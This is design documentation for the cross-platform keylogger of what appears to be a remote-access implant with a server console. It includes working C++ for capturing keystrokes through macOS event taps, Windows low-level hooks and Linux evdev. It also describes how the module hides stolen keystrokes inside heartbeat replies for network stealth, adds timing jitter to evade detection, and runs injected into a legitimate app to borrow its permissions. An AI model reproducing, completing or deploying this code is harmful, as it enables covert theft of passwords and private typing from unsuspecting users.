# Keylogger Engine

## 1. Overview

The keylogger captures keystrokes across all three target platforms using OS-native event hooks. It is activated on demand via the `KEYLOG_START` opcode from the server and deactivated via `KEYLOG_STOP`. Captured keystrokes are **piggybacked on PONG responses** (not sent as separate `KEYLOG_DATA` packets) for network stealth.

### Architecture

```
Server ──KEYLOG_START──→ Agent
                          │
                    KeyLogger::start()
                          │
               ┌──────────┴──────────┐
               ▼                     ▼
        CGEventTap (macOS)   WH_KEYBOARD_LL (Windows)
        evdev (Linux)
               │
               ▼
        m_buffer (mutex-protected, 1MB max)
               │
        Jitter Thread (500-3000ms delay)
               │
        m_keylog_pending_data (mutex-protected)
               │
        ┌──────┘
        ▼
Server ──PING──→ Agent ──PONG (with keystrokes)──→ Server
```

---

## 2. Activation Flow

### Server Side

1. User selects agent in the list and clicks the eye icon in `KeylogPanel`
2. `MainWindow::toggleKeylogState(true)` is called
3. Server sends `KEYLOG_START` (0x0100) to the agent
4. Agent IP is added to `m_activeKeylogIps`
5. A 1500ms poll timer starts (`m_keylogPollTimer`)
6. Every 1500ms, `KEYLOG_DUMP` (0x0102) is sent to each active agent

### Agent Side

```cpp
void Agent::handleKeylogStart() {
    m_keylogger.start();       // Platform-specific hook installation

    // Start jitter thread
    m_keylog_jitter_thread = std::thread([this]() {
        std::mt19937 rng(std::random_device{}());
        std::uniform_int_distribution<int> jitter_dist(500, 3000);

        while (m_keylog_jitter_running) {
            // Wait for KEYLOG_DUMP signal
            m_keylog_jitter_cv.wait_for(lock, 200ms,
                [this]() { return m_keylog_dump_requested.load(); });

            // Apply jitter delay
            std::this_thread::sleep_for(std::chrono::milliseconds(jitter_dist(rng)));

            // Dump keystrokes to shared pending buffer
            std::string keystrokes = m_keylogger.dump();
            {
                std::lock_guard<std::mutex> pending_lock(m_keylog_pending_mutex);
                if (m_keylog_pending_data.size() + keystrokes.size() <= MAX_BUFFER_SIZE) {
                    m_keylog_pending_data += keystrokes;
                }
            }
        }
    });
}
```

---

## 3. Stealth: PONG Piggybacking

Instead of sending dedicated `KEYLOG_DATA` packets (which would stand out in a network capture), keystrokes are embedded in **PONG heartbeat responses**:

```cpp
// Inside Agent::handleDispatching, for PING opcode:
if (opcode == PING) {
    std::string pong_payload;
    {
        std::lock_guard<std::mutex> lock(m_keylog_pending_mutex);
        if (!m_keylog_pending_data.empty()) {
            pong_payload = std::move(m_keylog_pending_data);
            m_keylog_pending_data.clear();
        }
    }
    m_transport.sendPacket(PONG, pong_payload);
}
```

The server-side handler extracts the payload:

```cpp
if (opcode == PONG) {
    if (!payload.empty()) {
        emit keylogReceived(ip, QString::fromStdString(sanitizeOutput(payload_str, 0, ...)));
    }
}
```

The server also handles `KEYLOG_DATA` (0x0108) as an alternative path, but the agent currently uses PONG piggybacking exclusively.

---

## 4. Platform Implementations

### 4.1 macOS — CGEventTap

```cpp
void KeyLogger::start() {
    CGEventMask eventMask = CGEventMaskBit(kCGEventKeyDown);

    m_event_tap = CGEventTapCreate(
        kCGSessionEventTap,       // Session-level tap
        kCGHeadInsertEventTap,
        kCGEventTapOptionListenOnly, // Passive observer — requires only Input Monitoring
        eventMask,
        eventCallback,            // Static callback → instance via refcon
        this
    );

    if (!m_event_tap) {
        // Needs Input Monitoring permission (System Settings → Privacy → Input Monitoring)
        return;
    }

    // Create run loop source and start CFRunLoop in dedicated thread
    m_runloop_source = CFMachPortCreateRunLoopSource(kCFAllocatorDefault, m_event_tap, 0);
    CFRunLoopAddSource(m_runloop, m_runloop_source, kCFRunLoopCommonModes);
    CGEventTapEnable(m_event_tap, true);
    CFRunLoopRun();
}
```

The event callback converts `CGKeyCode` to a string representation:

```cpp
CGEventRef KeyLogger::eventCallback(CGEventTapProxy proxy, CGEventType type,
                                     CGEventRef event, void* refcon) {
    if (type != kCGEventKeyDown) return event;

    KeyLogger* logger = static_cast<KeyLogger*>(refcon);
    CGKeyCode keycode = (CGKeyCode)CGEventGetIntegerValueField(event, kCGKeyboardEventKeycode);

    std::string key_str;
    if (keycode == 36) key_str = "[ENTER]";
    else if (keycode == 49) key_str = " ";
    else if (keycode == 51) key_str = "[BACKSPACE]";
    else if (keycode == 48) key_str = "[TAB]";
    else {
        UniChar chars[4];
        UniCharCount realLength;
        CGEventKeyboardGetUnicodeString(event, 4, &realLength, chars);
        if (realLength > 0) {
            key_str = std::string(1, (char)chars[0]);
        } else {
            key_str = "[KEY:" + std::to_string(keycode) + "]";
        }
    }
    logger->appendKeystroke(key_str);
    return event;  // Pass through — does NOT block the event
}
```

**Permission requirement**: `kCGSessionEventTap` requires **Input Monitoring** permissions (`kTCCServiceListenEvent`) on modern macOS — Accessibility alone is NOT sufficient for event taps. The injected target app (e.g., DBeaver) must be granted **Input Monitoring** in System Settings → Privacy & Security → Input Monitoring. Use `CGPreflightListenEventAccess()` to verify. The tap must be created with `kCGEventTapOptionListenOnly` (passive); `kCGEventTapOptionDefault` additionally requires Post access. See `scripts/regrant_tcc_accessibility.sh`.

### 4.2 Windows — WH_KEYBOARD_LL Hook

```cpp
void KeyLogger::start() {
    m_hook_thread = std::thread([this]() {
        m_keyboard_hook = SetWindowsHookEx(
            WH_KEYBOARD_LL,       // Low-level keyboard hook
            keyboardHookProc,
            GetModuleHandle(NULL),
            0                     // Global hook
        );
        // Message loop
        MSG msg;
        while (m_running && GetMessage(&msg, NULL, 0, 0) > 0) {
            TranslateMessage(&msg);
            DispatchMessage(&msg);
        }
    });
}
```

The callback processes `WM_KEYDOWN` messages, converting `vkCode` to characters via `ToUnicodeEx()` with keyboard layout awareness:

```cpp
KBDLLHOOKSTRUCT* kbd = reinterpret_cast<KBDLLHOOKSTRUCT*>(lParam);
BYTE keyboard_state[256];
GetKeyboardState(keyboard_state);
HKL layout = GetKeyboardLayout(thread_id);

WCHAR unicode_chars[5] = {0};
ToUnicodeEx(vk, kbd->scanCode, keyboard_state, unicode_chars, 4, 0, layout);
// Convert UTF-16 to UTF-8
```

### 4.3 Linux — evdev Polling

```cpp
void KeyLogger::start() {
    m_device_path = findKeyboardDevice();
    // Searches /dev/input/by-path/ for *-kbd entries, then iterates
    // /dev/input/event* and probes via EVIOCGBIT for EV_KEY + KEY_ENTER
    m_input_fd = ::open(m_device_path.c_str(), O_RDONLY | O_NONBLOCK);
    m_evdev_thread = std::thread(&KeyLogger::evdevLoop, this);
}
```

The polling loop uses `poll()` with 100ms timeout:

```cpp
void KeyLogger::evdevLoop() {
    struct pollfd pfd = { .fd = m_input_fd, .events = POLLIN };
    while (m_running) {
        int ret = poll(&pfd, 1, 100);
        if (ret <= 0) continue;

        struct input_event ev;
        read(m_input_fd, &ev, sizeof(ev));
        if (ev.type != EV_KEY || ev.value != 1) continue;  // Only key press

        // Track shift/caps/ctrl/alt modifiers
        // Map keycodes → characters with shift-aware tables
        // Skip ctrl+alt combos (shortcuts, not typed text)
        appendKeystroke(key_str);
    }
}
```

**Permission**: Requires `root` or `input` group membership to read `/dev/input/event*`.

---

## 5. Buffer Management

```cpp
// KeyLogger.hpp
static constexpr size_t MAX_BUFFER_SIZE = 1 * 1024 * 1024;  // 1 MB

// Thread-safe append
void KeyLogger::appendKeystroke(const std::string& stroke) {
    std::lock_guard<std::mutex> lock(m_mutex);
    if (m_buffer.size() + stroke.size() <= MAX_BUFFER_SIZE) {
        m_buffer += stroke;
    }
}

// Atomic dump + clear
std::string KeyLogger::dump() {
    std::lock_guard<std::mutex> lock(m_mutex);
    std::string current_buffer = std::move(m_buffer);
    m_buffer.clear();
    return current_buffer;
}
```

The jitter thread's condition variable is signaled on each `KEYLOG_DUMP`:

```cpp
void Agent::handleKeylogDump() {
    m_keylog_dump_requested = true;
    m_keylog_jitter_cv.notify_one();
}
```

---

## 6. Backspace Filtering

The `IntelAnalysisService` applies backspace filtering to reconstruct actual typed text:

```cpp
// IntelAnalysisService::processKeylog()
// Strips characters before [BACKSPACE] markers:
// "hel[BACKSPACE][BACKSPACE]x" → "x"
```

This is applied in the analysis pipeline, not in the keylogger itself.

---

## 7. Keylogger Stop

```cpp
void KeyLogger::stop() {
    m_running = false;

    // macOS: disable tap, stop run loop, clean up CF
    CGEventTapEnable(m_event_tap, false);
    CFRunLoopStop(m_runloop);
    m_runloop_thread.join();
    CFMachPortInvalidate(m_event_tap);
    CFRelease(m_runloop_source);
    CFRelease(m_event_tap);

    // Windows: unhook, post WM_QUIT
    UnhookWindowsHookEx(m_keyboard_hook);
    PostThreadMessage(m_hook_thread_id, WM_QUIT, 0, 0);
    m_hook_thread.join();

    // Linux: close fd, join thread
    close(m_input_fd);
    m_evdev_thread.join();
}
```

---

## 8. Server-Side Rendering

Keystrokes are displayed in `KeylogPanel`:

| Feature | Implementation |
|---|---|
| Real-time stream | `appendText()` → `m_keylogStream->appendPlainText(line)` |
| History reload | `loadHistory(uuid)` → DB query → clear + repopulate |
| Search filter | `filterKeylogStream(text)` → case-insensitive substring match |
| Max lines | 50,000 (`kMaxHistoryLines`) |
| Eye button state | Synced with `m_activeKeylogIps` on agent selection |
